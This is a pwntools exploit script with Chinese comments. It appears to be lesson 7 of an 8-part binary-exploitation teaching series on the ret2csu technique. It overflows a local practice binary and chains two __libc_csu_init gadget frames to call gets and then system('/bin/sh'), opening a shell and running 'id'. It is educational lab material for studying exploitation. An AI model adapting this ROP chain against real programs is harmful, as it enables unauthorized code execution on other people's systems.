#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 中级题：ret2csu
#   题目：64 位程序，要控制 rdi/rsi/rdx 三个参数；本机 glibc 2.35 已不再链入
#         __libc_csu_init，所以题目用汇编桩复刻了老版本 GCC 的指令序列。
#   思路：用 csu 两段 gadget 连调两次 —— 先 gets(buf) 把 "/bin/sh" 写进 .bss，
#         再 system(buf) 拿 shell。
import time
from pwn import *
from _ui import title, kv, step, note, result, show_checksec

context.log_level = 'error'
context.binary = elf = ELF('../ret2csu/ret2csu')

OFFSET = 40
csu = elf.symbols['__libc_csu_init']
POP6 = csu + 0x45                     # pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret
CALL = csu + 0x2b                     # mov rdx,r13; mov rsi,r14; mov edi,r15d; call [r12+rbx*8]
BUF = elf.symbols['buf']
GETS_GOT = elf.got['gets']
SYSTEM_GOT = elf.got['system']

title("7/8（中级）", "ret2csu —— 用 __libc_csu_init 的通用 gadget 控制三个参数")
show_checksec(elf)
kv("csu 地址", "__libc_csu_init=%#x  pop6=%#x  call=%#x" % (csu, POP6, CALL))
kv("关键地址", "buf=%#x  gets@got=%#x  system@got=%#x" % (BUF, GETS_GOT, SYSTEM_GOT))
kv("溢出偏移", "%d 字节（char s[0x20] + saved rbp）" % OFFSET)


def csu_frame(func_got, rdi, rsi, rdx):
    """一帧 csu 调用：pop6 装寄存器 → call 间接调用 → 尾部 add rsp,8 + 6 个 pop"""
    p = p64(POP6)
    p += p64(0) + p64(1)              # rbx=0, rbp=1：只循环一次
    p += p64(func_got)                # r12：函数指针所在的 GOT 表项地址
    p += p64(rdx) + p64(rsi) + p64(rdi)
    p += p64(CALL)
    p += b'B' * 8                     # gadget 末尾 add rsp, 8 消耗的 8 字节
    p += p64(0) * 6                   # 6 个 pop 的占位
    return p


step("第一帧：gets(buf)，把 \"/bin/sh\" 写进 .bss")
note("r12 = gets@got，rdi = buf，rsi = rdx = 0")
note("csu 的前段会把 r13/r14/r15 分别搬到 rdx/rsi/edi，再间接 call [r12+rbx*8]")

step("第二帧：system(buf)")
note("r12 = system@got，rdi = buf（此时 buf 里已经是 \"/bin/sh\"）")
note("两帧首尾相接：上一帧尾部 ret 正好落到下一帧的 pop6")

payload = b'A' * OFFSET
payload += csu_frame(GETS_GOT, BUF, 0, 0)
payload += csu_frame(SYSTEM_GOT, BUF, 0, 0)
payload += p64(0xdeadbeef)

io = process(elf.path)
io.recvuntil(b'Welcome to ret2csu~!\n')

step("发送 payload，共 %d 字节" % len(payload))
io.sendline(payload)

time.sleep(0.3)
step('第二次输入：把 "/bin/sh" 送进去，被 csu 调用的 gets 会写进 buf')
io.sendline(b'/bin/sh')

time.sleep(0.3)
step("已进入 shell，执行 id 验证：")
io.sendline(b'echo "===PWNED by ret2csu==="; id; exit')
result(io.recvall(timeout=5).decode('latin-1'))
